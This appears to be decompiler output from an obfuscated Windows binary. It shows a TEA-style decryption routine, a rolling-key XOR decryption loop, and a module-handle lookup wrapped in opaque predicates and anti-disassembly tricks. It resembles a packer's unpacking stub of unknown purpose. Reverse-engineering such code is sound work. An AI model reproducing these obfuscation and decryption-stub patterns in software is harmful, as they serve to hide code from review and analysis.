// WARNING: Removing unreachable block (ram,0x0041cffe)
// WARNING: Removing unreachable block (ram,0x0041cf75)
// WARNING: Removing unreachable block (ram,0x0041cf08)
// WARNING: Removing unreachable block (ram,0x0041ce7c)
// WARNING: Removing unreachable block (ram,0x0041cdfe)
// WARNING: Removing unreachable block (ram,0x0041ce62)
// WARNING: Removing unreachable block (ram,0x0041ce8a)
// WARNING: Removing unreachable block (ram,0x0041cf83)
// WARNING: Removing unreachable block (ram,0x0041d02d)
// WARNING: Removing unreachable block (ram,0x0041d0e2)
// WARNING: Removing unreachable block (ram,0x0041d10a)
// WARNING: Removing unreachable block (ram,0x0041d16e)
// WARNING: Removing unreachable block (ram,0x0041d196)
// WARNING: Removing unreachable block (ram,0x0041d23c)
// WARNING: Removing unreachable block (ram,0x0041cf16)
// WARNING: Removing unreachable block (ram,0x0041ce54)
// WARNING: Removing unreachable block (ram,0x0041d00a)
// WARNING: Removing unreachable block (ram,0x0041d005)
// WARNING: Removing unreachable block (ram,0x0041d214)
// WARNING: Heritage AFTER dead removal. Example location: s0x00000010 : 0x0041cf6c
// WARNING: Removing unreachable block (ram,0x0041d271)
// WARNING: Removing unreachable block (ram,0x0041d131)
// WARNING: Removing unreachable block (ram,0x0041cfaa)
// WARNING: Removing unreachable block (ram,0x0041ce25)
// WARNING: Removing unreachable block (ram,0x0041ceb1)
// WARNING: Removing unreachable block (ram,0x0041d010)
// WARNING: Removing unreachable block (ram,0x0041d1bd)
// WARNING: Removing unreachable block (ram,0x0041d03b)
// WARNING: Removing unreachable block (ram,0x0041d1e2)
// WARNING: Removing unreachable block (ram,0x0041d156)
// WARNING: Removing unreachable block (ram,0x0041ced9)
// WARNING: Removing unreachable block (ram,0x0041ced6)
// WARNING: Removing unreachable block (ram,0x0041ce4a)
// WARNING: Removing unreachable block (ram,0x0041ce4d)
// WARNING: Removing unreachable block (ram,0x0041d013)
// WARNING: Removing unreachable block (ram,0x0041d159)
// WARNING: Removing unreachable block (ram,0x0041d1e5)
// WARNING: Removing unreachable block (ram,0x0041d165)
// WARNING: Removing unreachable block (ram,0x0041cf0d)
// WARNING: Removing unreachable block (ram,0x0041ce59)
// WARNING: Removing unreachable block (ram,0x0041d032)
// WARNING: Removing unreachable block (ram,0x0041d219)
// WARNING: Removing unreachable block (ram,0x0041d16b)
// WARNING: Removing unreachable block (ram,0x0041d038)
// WARNING: Removing unreachable block (ram,0x0041cf13)
// WARNING: Removing unreachable block (ram,0x0041ce5f)
// WARNING: Removing unreachable block (ram,0x0041d21f)
// WARNING: Removing unreachable block (ram,0x0041d193)
// WARNING: Removing unreachable block (ram,0x0041ce87)
// WARNING: Removing unreachable block (ram,0x0041d247)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined1 * FUN_0041cdb9(void)

{
  byte *pbVar1;
  code *pcVar2;
  uint uVar3;
  undefined1 *puVar4;
  byte bVar5;
  bool bVar6;
  bool bVar7;
  undefined1 uVar8;
  uint *in_stack_0000000c;
  ushort in_stack_00000010;
  uint local_8;
  
  uVar3 = FUN_0040fe10((int *)0x0);
  puVar4 = (undefined1 *)(uVar3 / in_stack_00000010);
  if (7 < in_stack_00000010) {
    bVar7 = false;
    while (bVar6 = false, bVar7) {
      pbVar1 = (byte *)(in_stack_00000010 + 1);
      bVar5 = (byte)(in_stack_00000010 >> 8);
      bVar7 = CARRY1(*pbVar1,bVar5);
      *pbVar1 = *pbVar1 + bVar5;
    }
    while (!bVar6) {
      bVar6 = true;
    }
    while ((puVar4 = (undefined1 *)(uint)in_stack_00000010, (undefined1 *)0xf < puVar4 ||
           (in_stack_00000010 == 8))) {
      FUN_0041d2f9(in_stack_0000000c,(int *)&DAT_0042d4c8);
      in_stack_0000000c = in_stack_0000000c + 2;
      bVar7 = in_stack_00000010 < 8;
      in_stack_00000010 = in_stack_00000010 - 8;
      if (bVar7) goto LAB_0041cf7a_1;
      bVar7 = false;
      while (!bVar7) {
LAB_0041cf7a_1:
        bVar7 = true;
      }
      if ((in_stack_00000010 == local_8) &&
         (uVar3 = FUN_0041ee30((char)in_stack_00000010,(uint)in_stack_00000010,&DAT_0042d4d8),
         (uVar3 & 0xffff) != 0)) {
        bVar7 = CARRY4(DAT_0042d4d8,(uint)in_stack_00000010);
        DAT_0042d4d8 = DAT_0042d4d8 + in_stack_00000010;
        uVar8 = !bVar7 || bVar7;
        if (bVar7 && !bVar7) {
          pcVar2 = (code *)swi(0x20);
          (*pcVar2)();
        }
        if (!(bool)uVar8) {
          uVar8 = true;
        }
        if (!(bool)uVar8) {
          pcVar2 = (code *)swi(0x20);
          (*pcVar2)();
        }
      }
    }
    if (in_stack_00000010 < 8) goto LAB_0041d0d9_1;
    bVar7 = false;
    while (!bVar7) {
LAB_0041d0d9_1:
      bVar7 = true;
    }
    if (bVar7) goto LAB_0041d101_1;
    puVar4 = &DAT_90870972;
    bVar7 = false;
    while (!bVar7) {
LAB_0041d101_1:
      bVar7 = true;
    }
    if (!bVar7) {
      puVar4 = &DAT_90870972;
    }
    if (in_stack_00000010 != 0) {
      FUN_0041d2f9((uint *)((int)in_stack_0000000c + (in_stack_00000010 - 8)),(int *)&DAT_0042d4c8);
      puVar4 = (undefined1 *)FUN_0041d2f9(in_stack_0000000c,(int *)&DAT_0042d4c8);
      if ((undefined1 *)0xfffffff7 < &stack0xffffffe4) goto LAB_0041d2e0_1;
      bVar7 = false;
      while (!bVar7) {
LAB_0041d2e0_1:
        bVar7 = true;
      }
      if (!bVar7) {
        puVar4 = &DAT_90870972;
      }
    }
  }
  return puVar4;
}



// WARNING: Instruction at (ram,0x0041d339) overlaps instruction at (ram,0x0041d338)
// 
// WARNING: Removing unreachable block (ram,0x0041d406)
// WARNING: Removing unreachable block (ram,0x0041d40e)
// WARNING: Removing unreachable block (ram,0x0041d32d)
// WARNING: Removing unreachable block (ram,0x0041d33b)

void __cdecl FUN_0041d2f9(uint *param_1,int *param_2)

{
  code *pcVar1;
  uint uVar2;
  bool bVar3;
  int local_14;
  uint local_10;
  uint local_c;
  int local_8;
  
  local_c = *param_1;
  local_10 = param_1[1];
  local_14 = 0x20;
  if (&stack0xfffffffc < (undefined1 *)0x10) goto LAB_0041d332_1;
  bVar3 = false;
  while (!bVar3) {
LAB_0041d332_1:
    bVar3 = true;
  }
  local_8 = -0x3910c8e0;
  while (local_14 != 0) {
    uVar2 = local_c * 0x10 + param_2[2] ^ local_c + local_8 ^ (local_c >> 5) + param_2[3];
    bVar3 = uVar2 <= local_10;
    local_10 = local_10 - uVar2;
    if (!bVar3 && bVar3) {
      pcVar1 = (code *)swi(0x20);
      (*pcVar1)();
    }
    local_c = local_c - (local_10 * 0x10 + *param_2 ^ local_10 + local_8 ^
                        (local_10 >> 5) + param_2[1]);
    local_8 = local_8 + 0x61c88647;
    local_14 = local_14 + -1;
  }
  *param_1 = local_c;
  param_1[1] = local_10;
  return;
}



// WARNING: Instruction at (ram,0x0041dd57) overlaps instruction at (ram,0x0041dd56)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041d7a5)
// WARNING: Removing unreachable block (ram,0x0041d4ee)
// WARNING: Removing unreachable block (ram,0x0041d995)
// WARNING: Removing unreachable block (ram,0x0041d7d9)
// WARNING: Removing unreachable block (ram,0x0041d7d4)
// WARNING: Removing unreachable block (ram,0x0041d4b4)
// WARNING: Removing unreachable block (ram,0x0041d4c2)
// WARNING: Removing unreachable block (ram,0x0041d4c3)
// WARNING: Removing unreachable block (ram,0x0041d7e2)
// WARNING: Removing unreachable block (ram,0x0041d7df)
// WARNING: Removing unreachable block (ram,0x0041d914)
// WARNING: Removing unreachable block (ram,0x0041dab2)
// WARNING: Removing unreachable block (ram,0x0041dc34)
// WARNING: Removing unreachable block (ram,0x0041d93c)
// WARNING: Removing unreachable block (ram,0x0041dcb2)
// WARNING: Removing unreachable block (ram,0x0041dac0)
// WARNING: Removing unreachable block (ram,0x0041d860)
// WARNING: Removing unreachable block (ram,0x0041dc8a)
// WARNING: Removing unreachable block (ram,0x0041db58)
// WARNING: Removing unreachable block (ram,0x0041da7b)
// WARNING: Removing unreachable block (ram,0x0041d94a)
// WARNING: Removing unreachable block (ram,0x0041d888)
// WARNING: Removing unreachable block (ram,0x0041d7fc)
// WARNING: Removing unreachable block (ram,0x0041d685)
// WARNING: Removing unreachable block (ram,0x0041d607)
// WARNING: Removing unreachable block (ram,0x0041d60f)
// WARNING: Removing unreachable block (ram,0x0041d553)
// WARNING: Removing unreachable block (ram,0x0041d52b)
// WARNING: Removing unreachable block (ram,0x0041d4e6)
// WARNING: Removing unreachable block (ram,0x0041d513)
// WARNING: Removing unreachable block (ram,0x0041d545)
// WARNING: Removing unreachable block (ram,0x0041d5df)
// WARNING: Removing unreachable block (ram,0x0041d66b)
// WARNING: Removing unreachable block (ram,0x0041d693)
// WARNING: Removing unreachable block (ram,0x0041d80a)
// WARNING: Removing unreachable block (ram,0x0041d896)
// WARNING: Removing unreachable block (ram,0x0041d99d)
// WARNING: Removing unreachable block (ram,0x0041da83)
// WARNING: Removing unreachable block (ram,0x0041db72)
// WARNING: Removing unreachable block (ram,0x0041dc98)
// WARNING: Removing unreachable block (ram,0x0041dca0)
// WARNING: Removing unreachable block (ram,0x0041dc6d)
// WARNING: Removing unreachable block (ram,0x0041d86e)
// WARNING: Removing unreachable block (ram,0x0041dada)
// WARNING: Removing unreachable block (ram,0x0041dcc0)
// WARNING: Removing unreachable block (ram,0x0041d9cc)
// WARNING: Removing unreachable block (ram,0x0041dd59)
// WARNING: Removing unreachable block (ram,0x0041dd61)
// WARNING: Removing unreachable block (ram,0x0041dd2e)
// WARNING: Removing unreachable block (ram,0x0041db80)
// WARNING: Removing unreachable block (ram,0x0041da02)
// WARNING: Removing unreachable block (ram,0x0041d922)
// WARNING: Removing unreachable block (ram,0x0041d479)
// WARNING: Removing unreachable block (ram,0x0041dab7)
// WARNING: Removing unreachable block (ram,0x0041dc0c)
// WARNING: Removing unreachable block (ram,0x0041d9c5)
// WARNING: Removing unreachable block (ram,0x0041d9c2)
// WARNING: Removing unreachable block (ram,0x0041d5f9)
// WARNING: Removing unreachable block (ram,0x0041d5fa)
// WARNING: Removing unreachable block (ram,0x0041d516)
// WARNING: Removing unreachable block (ram,0x0041d51d)
// WARNING: Removing unreachable block (ram,0x0041d801)
// WARNING: Removing unreachable block (ram,0x0041dbfe)
// WARNING: Removing unreachable block (ram,0x0041dd4b)
// WARNING: Removing unreachable block (ram,0x0041db43)
// WARNING: Removing unreachable block (ram,0x0041d9da)
// WARNING: Removing unreachable block (ram,0x0041dc5b)
// WARNING: Removing unreachable block (ram,0x0041da29)
// WARNING: Removing unreachable block (ram,0x0041dc26)
// WARNING: Removing unreachable block (ram,0x0041d9d1)
// WARNING: Removing unreachable block (ram,0x0041d807)
// WARNING: Removing unreachable block (ram,0x0041d522)
// WARNING: Removing unreachable block (ram,0x0041d57a)
// WARNING: Removing unreachable block (ram,0x0041d6ba)
// WARNING: Removing unreachable block (ram,0x0041d8bd)
// WARNING: Removing unreachable block (ram,0x0041dae8)
// WARNING: Removing unreachable block (ram,0x0041d831)
// WARNING: Removing unreachable block (ram,0x0041dabd)
// WARNING: Heritage AFTER dead removal. Example location: s0x00000010 : 0x0041d6cc
// WARNING: Removing unreachable block (ram,0x0041d9f9)
// WARNING: Removing unreachable block (ram,0x0041d9f4)
// WARNING: Removing unreachable block (ram,0x0041db0c)
// WARNING: Removing unreachable block (ram,0x0041d859)
// WARNING: Removing unreachable block (ram,0x0041dc80)
// WARNING: Removing unreachable block (ram,0x0041d9d7)
// WARNING: Removing unreachable block (ram,0x0041d5a2)
// WARNING: Removing unreachable block (ram,0x0041d528)
// WARNING: Removing unreachable block (ram,0x0041d59f)
// WARNING: Removing unreachable block (ram,0x0041d856)
// WARNING: Removing unreachable block (ram,0x0041d8e2)
// WARNING: Removing unreachable block (ram,0x0041db0f)
// WARNING: Removing unreachable block (ram,0x0041dae5)
// WARNING: Removing unreachable block (ram,0x0041dce7)
// WARNING: Removing unreachable block (ram,0x0041d8e5)
// WARNING: Removing unreachable block (ram,0x0041d5d6)
// WARNING: Removing unreachable block (ram,0x0041d5d1)
// WARNING: Removing unreachable block (ram,0x0041dd0c)
// WARNING: Removing unreachable block (ram,0x0041d9ff)
// WARNING: Removing unreachable block (ram,0x0041d550)
// WARNING: Removing unreachable block (ram,0x0041d865)
// WARNING: Removing unreachable block (ram,0x0041d919)
// WARNING: Removing unreachable block (ram,0x0041dba7)
// WARNING: Removing unreachable block (ram,0x0041db4f)
// WARNING: Removing unreachable block (ram,0x0041db4a)
// WARNING: Removing unreachable block (ram,0x0041dc83)
// WARNING: Removing unreachable block (ram,0x0041db55)
// WARNING: Removing unreachable block (ram,0x0041d5dc)
// WARNING: Removing unreachable block (ram,0x0041d86b)
// WARNING: Removing unreachable block (ram,0x0041d91f)
// WARNING: Removing unreachable block (ram,0x0041dbcc)
// WARNING: Removing unreachable block (ram,0x0041d947)
// WARNING: Removing unreachable block (ram,0x0041d893)
// WARNING: Removing unreachable block (ram,0x0041d62e)
// WARNING: Removing unreachable block (ram,0x0041d604)
// WARNING: Removing unreachable block (ram,0x0041db7d)
// WARNING: Removing unreachable block (ram,0x0041dc8f)
// WARNING: Removing unreachable block (ram,0x0041dd0f)
// WARNING: Removing unreachable block (ram,0x0041dbcf)
// WARNING: Removing unreachable block (ram,0x0041d656)
// WARNING: Removing unreachable block (ram,0x0041d653)
// WARNING: Removing unreachable block (ram,0x0041dc95)
// WARNING: Removing unreachable block (ram,0x0041d662)
// WARNING: Removing unreachable block (ram,0x0041d65d)
// WARNING: Removing unreachable block (ram,0x0041dc03)
// WARNING: Removing unreachable block (ram,0x0041dcbd)
// WARNING: Removing unreachable block (ram,0x0041d668)
// WARNING: Removing unreachable block (ram,0x0041dc09)
// WARNING: Removing unreachable block (ram,0x0041d690)
// WARNING: Removing unreachable block (ram,0x0041dc31)
// WARNING: Restarted to delay deadcode elimination for space: stack

void FUN_0041d444(void)

{
  uint uVar1;
  ushort uVar2;
  byte *extraout_ECX;
  byte *pbVar3;
  bool bVar4;
  byte *in_stack_0000000c;
  ushort in_stack_00000010;
  byte *in_stack_00000014;
  uint local_c;
  uint local_8;
  
  FUN_0040fe10((int *)0x0);
  if ((undefined1 *)0xfffffffb < &stack0xffffffe4) goto LAB_0041d470_1;
  bVar4 = false;
  while (!bVar4) {
LAB_0041d470_1:
    bVar4 = true;
  }
  bVar4 = false;
  while (!bVar4) {
    bVar4 = true;
  }
                    // WARNING: Bad instruction - Truncating control flow here
  if (7 < in_stack_00000010) {
    while (uVar2 = in_stack_00000010 - 1, in_stack_00000010 != 0) {
      *in_stack_0000000c = *in_stack_0000000c ^ (byte)DAT_0042d4d8;
      *in_stack_0000000c = *in_stack_0000000c ^ (byte)((uint)DAT_0042d4d8 >> 8);
      *in_stack_0000000c = *in_stack_0000000c ^ (byte)((uint)DAT_0042d4d8 >> 0x10);
      *in_stack_0000000c = *in_stack_0000000c ^ (byte)((uint)DAT_0042d4d8 >> 0x18);
      *in_stack_0000000c = *in_stack_0000000c ^ *in_stack_00000014;
      DAT_0042d4d8 = DAT_0042d4d8 + *in_stack_0000000c;
      in_stack_0000000c = in_stack_0000000c + 1;
      in_stack_00000014 = in_stack_00000014 + 1;
      pbVar3 = in_stack_00000014;
      if ((uVar2 == local_c) &&
         (uVar1 = FUN_0041ee30((char)in_stack_00000014,(uint)uVar2,(uint *)&DAT_0042d4d8),
         pbVar3 = extraout_ECX, (uVar1 & 0xffff) != 0)) {
        pbVar3 = DAT_0042d4d8 + uVar2;
        DAT_0042d4d8 = pbVar3;
      }
      in_stack_00000010 = uVar2;
      if ((uVar2 & 0xf) == 0) {
        FUN_0041f02b(pbVar3,&local_8);
        bVar4 = CARRY4((uint)DAT_0042d4d8,local_8);
        DAT_0042d4d8 = DAT_0042d4d8 + local_8;
        if (bVar4) goto LAB_0041dd50_1;
        bVar4 = false;
        while (!bVar4) {
LAB_0041dd50_1:
          bVar4 = true;
        }
      }
    }
  }
  return;
}



// WARNING: Instruction at (ram,0x0041df84) overlaps instruction at (ram,0x0041df83)
// 
// WARNING: Removing unreachable block (ram,0x0041df49)
// WARNING: Removing unreachable block (ram,0x0041dfdb)
// WARNING: Removing unreachable block (ram,0x0041df86)
// WARNING: Removing unreachable block (ram,0x0041df5b)
// WARNING: Removing unreachable block (ram,0x0041ded4)
// WARNING: Removing unreachable block (ram,0x0041deac)
// WARNING: Removing unreachable block (ram,0x0041de20)
// WARNING: Removing unreachable block (ram,0x0041ddf8)
// WARNING: Removing unreachable block (ram,0x0041dd94)
// WARNING: Removing unreachable block (ram,0x0041ddea)
// WARNING: Removing unreachable block (ram,0x0041de12)
// WARNING: Removing unreachable block (ram,0x0041de9e)
// WARNING: Removing unreachable block (ram,0x0041dec6)
// WARNING: Removing unreachable block (ram,0x0041df46)
// WARNING: Removing unreachable block (ram,0x0041df50)
// WARNING: Removing unreachable block (ram,0x0041df55)
// WARNING: Removing unreachable block (ram,0x0041df5e)
// WARNING: Removing unreachable block (ram,0x0041df7d)
// WARNING: Removing unreachable block (ram,0x0041df78)
// WARNING: Removing unreachable block (ram,0x0041dfe3)
// WARNING: Removing unreachable block (ram,0x0041defb)
// WARNING: Removing unreachable block (ram,0x0041de47)
// WARNING: Removing unreachable block (ram,0x0041ddbb)
// WARNING: Removing unreachable block (ram,0x0041df83)
// WARNING: Removing unreachable block (ram,0x0041de6f)
// WARNING: Removing unreachable block (ram,0x0041dde3)
// WARNING: Removing unreachable block (ram,0x0041dde0)
// WARNING: Removing unreachable block (ram,0x0041de6c)
// WARNING: Removing unreachable block (ram,0x0041e00b)
// WARNING: Removing unreachable block (ram,0x0041ddef)
// WARNING: Removing unreachable block (ram,0x0041dea3)
// WARNING: Removing unreachable block (ram,0x0041ddf5)
// WARNING: Removing unreachable block (ram,0x0041dea9)
// WARNING: Removing unreachable block (ram,0x0041de1d)
// WARNING: Removing unreachable block (ram,0x0041ded1)

void __fastcall FUN_0041dd82(int param_1,undefined4 param_2,undefined1 *param_3)

{
  ushort uVar1;
  bool in_CF;
  bool bVar2;
  
  if (in_CF) goto LAB_0041dd8b_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0041dd8b_1:
    bVar2 = true;
  }
  for (uVar1 = 0; uVar1 < 0x10; uVar1 = uVar1 + 1) {
    if (param_3 == (undefined1 *)0x0) {
      (&DAT_0042d4c8)[uVar1] = (char)uVar1;
    }
    else {
      (&DAT_0042d4c8)[uVar1] = *param_3;
      param_3 = param_3 + 1;
    }
  }
  return;
}



// WARNING: Instruction at (ram,0x0041e5da) overlaps instruction at (ram,0x0041e5d9)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041e498)
// WARNING: Removing unreachable block (ram,0x0041e402)
// WARNING: Removing unreachable block (ram,0x0041e56b)
// WARNING: Removing unreachable block (ram,0x0041e467)
// WARNING: Removing unreachable block (ram,0x0041e5dc)
// WARNING: Removing unreachable block (ram,0x0041e5b4)
// WARNING: Removing unreachable block (ram,0x0041e4fd)
// WARNING: Removing unreachable block (ram,0x0041e4d5)
// WARNING: Removing unreachable block (ram,0x0041e4c0)
// WARNING: Removing unreachable block (ram,0x0041e43f)
// WARNING: Removing unreachable block (ram,0x0041e3a5)
// WARNING: Removing unreachable block (ram,0x0041e3ad)
// WARNING: Removing unreachable block (ram,0x0041e37d)
// WARNING: Removing unreachable block (ram,0x0041e300)
// WARNING: Removing unreachable block (ram,0x0041e243)
// WARNING: Removing unreachable block (ram,0x0041e21b)
// WARNING: Removing unreachable block (ram,0x0041e1b7)
// WARNING: Removing unreachable block (ram,0x0041e18f)
// WARNING: Removing unreachable block (ram,0x0041e103)
// WARNING: Removing unreachable block (ram,0x0041e077)
// WARNING: Removing unreachable block (ram,0x0041e05d)
// WARNING: Removing unreachable block (ram,0x0041e0e9)
// WARNING: Removing unreachable block (ram,0x0041e0ef)
// WARNING: Removing unreachable block (ram,0x0041e111)
// WARNING: Removing unreachable block (ram,0x0041e1c5)
// WARNING: Removing unreachable block (ram,0x0041e229)
// WARNING: Removing unreachable block (ram,0x0041e251)
// WARNING: Removing unreachable block (ram,0x0041e2e6)
// WARNING: Removing unreachable block (ram,0x0041e30e)
// WARNING: Removing unreachable block (ram,0x0041e397)
// WARNING: Removing unreachable block (ram,0x0041e436)
// WARNING: Removing unreachable block (ram,0x0041e431)
// WARNING: Removing unreachable block (ram,0x0041e459)
// WARNING: Removing unreachable block (ram,0x0041e4bd)
// WARNING: Removing unreachable block (ram,0x0041e4c7)
// WARNING: Removing unreachable block (ram,0x0041e4ef)
// WARNING: Removing unreachable block (ram,0x0041e5ce)
// WARNING: Removing unreachable block (ram,0x0041e19d)
// WARNING: Removing unreachable block (ram,0x0041e085)
// WARNING: Removing unreachable block (ram,0x0041e45e)
// WARNING: Removing unreachable block (ram,0x0041e36f)
// WARNING: Removing unreachable block (ram,0x0041e0ac)
// WARNING: Removing unreachable block (ram,0x0041e43c)
// WARNING: Removing unreachable block (ram,0x0041e4cc)
// WARNING: Heritage AFTER dead removal. Example location: s0xfffffff4 : 0x0041e541
// WARNING: Removing unreachable block (ram,0x0041e4d2)
// WARNING: Removing unreachable block (ram,0x0041e138)
// WARNING: Removing unreachable block (ram,0x0041e0d1)
// WARNING: Removing unreachable block (ram,0x0041e0d4)
// WARNING: Removing unreachable block (ram,0x0041e1ec)
// WARNING: Removing unreachable block (ram,0x0041e278)
// WARNING: Removing unreachable block (ram,0x0041e464)
// WARNING: Removing unreachable block (ram,0x0041e524)
// WARNING: Removing unreachable block (ram,0x0041e0e0)
// WARNING: Removing unreachable block (ram,0x0041e0db)
// WARNING: Removing unreachable block (ram,0x0041e2a0)
// WARNING: Removing unreachable block (ram,0x0041e29d)
// WARNING: Removing unreachable block (ram,0x0041e211)
// WARNING: Removing unreachable block (ram,0x0041e15d)
// WARNING: Removing unreachable block (ram,0x0041e160)
// WARNING: Removing unreachable block (ram,0x0041e214)
// WARNING: Removing unreachable block (ram,0x0041e4fa)
// WARNING: Removing unreachable block (ram,0x0041e194)
// WARNING: Removing unreachable block (ram,0x0041e0e6)
// WARNING: Removing unreachable block (ram,0x0041e220)
// WARNING: Removing unreachable block (ram,0x0041e19a)
// WARNING: Removing unreachable block (ram,0x0041e10e)
// WARNING: Removing unreachable block (ram,0x0041e226)
// WARNING: Removing unreachable block (ram,0x0041e1c2)
// WARNING: Removing unreachable block (ram,0x0041e24e)
// WARNING: Restarted to delay deadcode elimination for space: stack

byte * __fastcall FUN_0041e049(undefined2 param_1,undefined4 param_2)

{
  code *pcVar1;
  HMODULE pHVar2;
  byte *pbVar3;
  int extraout_ECX;
  undefined2 extraout_var;
  undefined4 extraout_EDX;
  undefined1 uVar4;
  bool bVar5;
  undefined2 in_stack_00000004;
  
  if (&stack0xfffffffc < (undefined1 *)0x8) goto LAB_0041e054_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e054_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_0041e07c_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e07c_1:
    bVar5 = true;
  }
  bVar5 = true;
  GetCurrentProcess();
  if (bVar5) goto LAB_0041e2dd_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e2dd_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_0041e305_1;
  uVar4 = false;
  while (!(bool)uVar4) {
LAB_0041e305_1:
    uVar4 = true;
  }
  pHVar2 = GetModuleHandleA((LPCSTR)0x0);
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  if ((bool)uVar4) goto LAB_0041e374_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e374_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_0041e39c_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e39c_1:
    bVar5 = true;
  }
  if (!bVar5) {
    bVar5 = true;
  }
  if (!bVar5) {
    pcVar1 = (code *)swi(0x20);
    (*pcVar1)();
  }
  FUN_0040bae0(&stack0xfffffff4,1);
  FUN_0041dd82(extraout_ECX,extraout_EDX,(undefined1 *)0x0);
  FUN_0041b7ad(CONCAT22(extraout_var,in_stack_00000004),(int)pHVar2);
  pbVar3 = (byte *)FUN_0040bba0(&stack0xfffffff4);
  if ((undefined1 *)0xfffffffb < &stack0xfffffff0) goto LAB_0041e5ab_1;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e5ab_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_0041e5d3_1;
  pbVar3 = &DAT_90870972;
  bVar5 = false;
  while (!bVar5) {
LAB_0041e5d3_1:
    bVar5 = true;
  }
  if (!bVar5) {
    pbVar3 = &DAT_90870972;
  }
  return pbVar3;
}



// WARNING: Instruction at (ram,0x0041ec83) overlaps instruction at (ram,0x0041ec82)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041e96d)
// WARNING: Removing unreachable block (ram,0x0041e613)
// WARNING: Removing unreachable block (ram,0x0041ecc2)
// WARNING: Removing unreachable block (ram,0x0041e9a1)
// WARNING: Removing unreachable block (ram,0x0041e99c)
// WARNING: Removing unreachable block (ram,0x0041e704)
// WARNING: Removing unreachable block (ram,0x0041e7d0)
// WARNING: Removing unreachable block (ram,0x0041ec85)
// WARNING: Removing unreachable block (ram,0x0041ec8d)
// WARNING: Removing unreachable block (ram,0x0041ec5d)
// WARNING: Removing unreachable block (ram,0x0041eba8)
// WARNING: Removing unreachable block (ram,0x0041eb80)
// WARNING: Removing unreachable block (ram,0x0041eb0e)
// WARNING: Removing unreachable block (ram,0x0041ea50)
// WARNING: Removing unreachable block (ram,0x0041e9d2)
// WARNING: Removing unreachable block (ram,0x0041e9aa)
// WARNING: Removing unreachable block (ram,0x0041e910)
// WARNING: Removing unreachable block (ram,0x0041e8e8)
// WARNING: Removing unreachable block (ram,0x0041e884)
// WARNING: Removing unreachable block (ram,0x0041e85c)
// WARNING: Removing unreachable block (ram,0x0041e790)
// WARNING: Removing unreachable block (ram,0x0041e72c)
// WARNING: Removing unreachable block (ram,0x0041e678)
// WARNING: Removing unreachable block (ram,0x0041e650)
// WARNING: Removing unreachable block (ram,0x0041e638)
// WARNING: Removing unreachable block (ram,0x0041e63b)
// WARNING: Removing unreachable block (ram,0x0041e66a)
// WARNING: Removing unreachable block (ram,0x0041e6f6)
// WARNING: Removing unreachable block (ram,0x0041e71e)
// WARNING: Removing unreachable block (ram,0x0041e782)
// WARNING: Removing unreachable block (ram,0x0041e7c2)
// WARNING: Removing unreachable block (ram,0x0041e84e)
// WARNING: Removing unreachable block (ram,0x0041e876)
// WARNING: Removing unreachable block (ram,0x0041e8da)
// WARNING: Removing unreachable block (ram,0x0041e902)
// WARNING: Removing unreachable block (ram,0x0041e9c4)
// WARNING: Removing unreachable block (ram,0x0041ea36)
// WARNING: Removing unreachable block (ram,0x0041ea5e)
// WARNING: Removing unreachable block (ram,0x0041eb1c)
// WARNING: Removing unreachable block (ram,0x0041eb9a)
// WARNING: Removing unreachable block (ram,0x0041ec77)
// WARNING: Removing unreachable block (ram,0x0041ec78)
// WARNING: Removing unreachable block (ram,0x0041eaf4)
// WARNING: Removing unreachable block (ram,0x0041e642)
// WARNING: Removing unreachable block (ram,0x0041e9c9)
// WARNING: Removing unreachable block (ram,0x0041e7f7)
// WARNING: Removing unreachable block (ram,0x0041e647)
// WARNING: Removing unreachable block (ram,0x0041e9a7)
// WARNING: Removing unreachable block (ram,0x0041eb72)
// WARNING: Removing unreachable block (ram,0x0041eb43)
// WARNING: Removing unreachable block (ram,0x0041e9f9)
// WARNING: Removing unreachable block (ram,0x0041e937)
// WARNING: Removing unreachable block (ram,0x0041e8ab)
// WARNING: Removing unreachable block (ram,0x0041e81c)
// WARNING: Removing unreachable block (ram,0x0041e69f)
// WARNING: Removing unreachable block (ram,0x0041e64d)
// WARNING: Removing unreachable block (ram,0x0041e753)
// WARNING: Removing unreachable block (ram,0x0041e81f)
// WARNING: Removing unreachable block (ram,0x0041e9cf)
// WARNING: Removing unreachable block (ram,0x0041ea85)
// WARNING: Removing unreachable block (ram,0x0041ebcf)
// WARNING: Removing unreachable block (ram,0x0041ebf4)
// WARNING: Removing unreachable block (ram,0x0041eb68)
// WARNING: Removing unreachable block (ram,0x0041eaaa)
// WARNING: Removing unreachable block (ram,0x0041ea1e)
// WARNING: Removing unreachable block (ram,0x0041e8d0)
// WARNING: Removing unreachable block (ram,0x0041e77b)
// WARNING: Removing unreachable block (ram,0x0041e6c7)
// WARNING: Removing unreachable block (ram,0x0041e675)
// WARNING: Removing unreachable block (ram,0x0041e6c4)
// WARNING: Removing unreachable block (ram,0x0041e778)
// WARNING: Removing unreachable block (ram,0x0041e853)
// WARNING: Removing unreachable block (ram,0x0041e8d3)
// WARNING: Removing unreachable block (ram,0x0041ea21)
// WARNING: Removing unreachable block (ram,0x0041eaad)
// WARNING: Removing unreachable block (ram,0x0041eb6b)
// WARNING: Removing unreachable block (ram,0x0041ebf7)
// WARNING: Removing unreachable block (ram,0x0041ea2d)
// WARNING: Removing unreachable block (ram,0x0041ea28)
// WARNING: Removing unreachable block (ram,0x0041e8df)
// WARNING: Removing unreachable block (ram,0x0041e859)
// WARNING: Removing unreachable block (ram,0x0041e6fb)
// WARNING: Removing unreachable block (ram,0x0041e787)
// WARNING: Removing unreachable block (ram,0x0041eb77)
